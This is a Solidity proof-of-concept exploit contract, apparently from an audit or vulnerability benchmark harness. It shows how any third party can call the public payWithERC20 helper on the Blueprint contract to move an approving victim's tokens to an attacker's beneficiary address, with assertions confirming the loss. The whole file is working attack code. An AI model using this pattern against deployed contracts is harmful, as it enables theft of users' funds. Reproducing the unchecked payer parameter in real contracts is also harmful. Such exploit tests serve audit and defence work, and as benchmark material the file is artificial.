// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_526_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0x1234);
        address relayer = address(0xBEEF);
        address beneficiary = address(0xCAFE);
        uint256 amount = 100e18;

        // Victim holds tokens before the harness snapshots balances.
        mockToken.mint(victim, 1000e18);

        _victim(victim);
        _attacker(beneficiary);
        _protocol(address(blueprint));

        // Normal protocol setup: victim approves Blueprint to spend payment token.
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        // Relayer calls the public payment helper, redirecting victim funds to a fresh beneficiary.
        vm.prank(relayer);
        blueprint.payWithERC20(address(mockToken), amount, victim, beneficiary);

        assertEq(mockToken.balanceOf(victim), 900e18, "victim did not lose funds");
        assertEq(mockToken.balanceOf(beneficiary), amount, "beneficiary did not receive funds");
        assertEq(mockToken.balanceOf(relayer), 0, "relayer should not receive funds");

        _impact("token_decimals", 18);
    }
}
